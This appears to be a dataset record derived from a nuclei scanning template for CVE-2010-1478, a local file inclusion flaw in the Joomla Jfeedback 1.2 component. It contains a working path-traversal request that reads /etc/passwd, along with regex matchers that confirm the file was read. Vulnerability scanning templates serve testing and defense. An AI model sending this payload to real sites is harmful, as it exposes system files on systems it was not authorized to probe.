# Slot: 45fc0c6a9a04dbde
## Domain
security/nuclei/medium

## Invariant
Joomla! Component Jfeedback 1.2 - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, ternaria, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1478.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_jfeedback&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
5vD+BCnw9Af+8Ab/AfkG/usO/P4BBhj3+QUC9P7GEvr6CgMI8/P+B/4D+vft6gQGCAIT8fYEAwcTEPsP/gfHEwcB+ujwCu0KCiMSBQwB9gDq/wIIABIFGxEG++ojAeP7Ewz7f+X3/PYKEAnvDQQMBwDn9+sD+PX/EgEd7g4IAA4THPAIBQD6CfkIEgr19O/vCRvvDfry/h7qHf8D+P78Agzg/Cvv1fASEPr8DAnwAwwDIgcNA/3yHPXu8ffxAuXz9+4T+ffyDuIvDAUU5vwA9fbu7g4SCOME6iIiD/f1944F+vvr5woS9AQOC+7r7gMX7PAL+vvuCAgKMQkA5QwmAun93/IXAgoJ/wjkCO0B8gv0/Aj3Ihv5BgT6/xgF/O8PAQ78HvDxIAHwCAz39gQDCAEOAvYL9fAOAPj59gAU9K39DgX4CQDe7gX2C/4C/gsPEiDt+xA/DuYJ8PcB/fQKGg4N/QEAC/LyDecGBN34+gP0FP0EAwsLDvb1/gb3Bg7s

## Metadata
- source: marked
- severity: medium
